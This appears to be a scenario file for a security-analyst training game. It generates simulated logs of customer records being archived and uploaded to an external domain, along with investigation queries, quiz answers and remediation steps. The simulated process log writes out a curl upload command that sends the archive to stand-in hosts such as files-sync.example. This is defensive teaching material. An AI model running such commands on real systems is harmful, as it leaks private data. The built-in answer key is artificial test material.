import { ask, query, commands, fixes } from './kit.js';

export default {
  id: 'data-exfiltration', name: 'Data exfiltration', technique: 'T1048', level: 'Intermediate',
  build(w) {
    const { server, victim: u, rng } = w;
    const ip = w.externalIp();
    const domain = rng.pick(['files-sync.example', 'cloud-drop.example', 'share-fast.example']);
    let t = w.start();
    w.auth(t, { account: u.name, ip: u.ip, ok: true });
    const session = w.session(u.name, server.name, u.ip, t, { malicious: true });
    const dir = w.pick('D:\\Shares\\Customers\\', '/srv/data/customers/');
    for (let i = 1; i <= 25; i++) w.file((t += rng.int(1, 4)), { account: u.name, action: 'Read', path: `${dir}record-${String(i).padStart(3, '0')}.csv` });
    const archive = w.addFile(server.name, w.pick('C:\\Users\\Public\\backup.zip', '/tmp/backup.tar.gz'), { malicious: true });
    w.file((t += 30), { account: u.name, action: 'Create', path: archive });
    w.proc(t, server.name, u.name, w.pick('powershell.exe', 'tar'), w.pick(`Compress-Archive ${dir}* ${archive}`, `tar czf ${archive} ${dir}`), w.pick('cmd.exe', 'bash'));
    const pid = w.proc((t += 40), server.name, u.name, 'curl', `curl -T ${archive} https://${domain}/upload`, w.pick('cmd.exe', 'bash'), { alive: true, malicious: true });
    let total = 0;
    for (let i = 0; i < 6; i++) { const sent = rng.int(60, 90) * 1000000; total += sent; w.net((t += 60), { src: server.ip, dest: ip, domain, sent, received: 2000 }); }
    w.connect(server.name, `${ip}:443`, { pid });
    const fix = fixes(w);
    return {
      incident: { title: `Large outbound transfer from ${server.name}`, severity: 'Medium', host: server.name, start: t, rule: 'More than 200 MB sent to a single external address in 10 minutes' },
      severity: 'Critical',
      story: `${u.name} read the customer records, compressed them to ${archive} and uploaded them to ${domain} (${ip}). Legal and privacy teams should be told.`,
      advice: `Limit outbound uploads, and alert on bulk file reads.`,
      questions: [
        ask.account(u.name), ask.ip(ip, 'Destination IP address'),
        ask.text('domain', 'Destination domain', domain, `The data went to ${domain}.`),
        ask.text('file', 'Full path of the file being sent', archive, `The staged archive was ${archive}.`),
      ],
      affected: [server.name],
      steps: [
        query('Measure the transfer', 'Exfiltration shows up as unusually large amounts going OUT. sum() adds a column up.', 'Total the bytes sent by destination.', 'NetworkLogs\n| summarize total=sum(BytesSent) by DestinationIP, Domain\n| sort by total desc', 'NetworkLogs', (r) => r.DestinationIP === ip && r.total >= total),
        query('What was collected?', 'Data is usually gathered and compressed before it leaves.', 'Look for a new archive.', 'FileLogs\n| where Action == "Create"', 'FileLogs', (r) => r.FilePath === archive),
        query('Who and how?', 'Tie the transfer to a process and an account.', 'Search process command lines.', `ProcessLogs\n| where CommandLine contains "${domain}"`, 'ProcessLogs', (r) => r.PID === pid),
        query('What did they read?', 'This tells the business what may have been lost.', 'Count file reads by account.', 'FileLogs\n| where Action == "Read"\n| summarize count() by Account', 'FileLogs', (r) => r.Account === u.name && r.count_ >= 25),
        commands('Check the live host', 'Is the upload still running?', 'Look at processes and connections.', server.name, w.pick('Get-Process\nGet-NetTCPConnection', 'ps aux\nss -tnp')),
      ],
      fixes: [fix.kill(pid, server.name, 'Stop the upload first: every second sends more data.'), fix.block(ip), fix.blockDomain(domain), fix.quarantine(archive, server.name), fix.endSession(session, server.name), fix.reset(u.name)],
      hints: [
        'Add up bytes by destination.',
        'Work backwards: what was sent, which process sent it, and who ran it?',
        'Stop the transfer, the destination, the staged data and the access.',
      ],
    };
  },
};
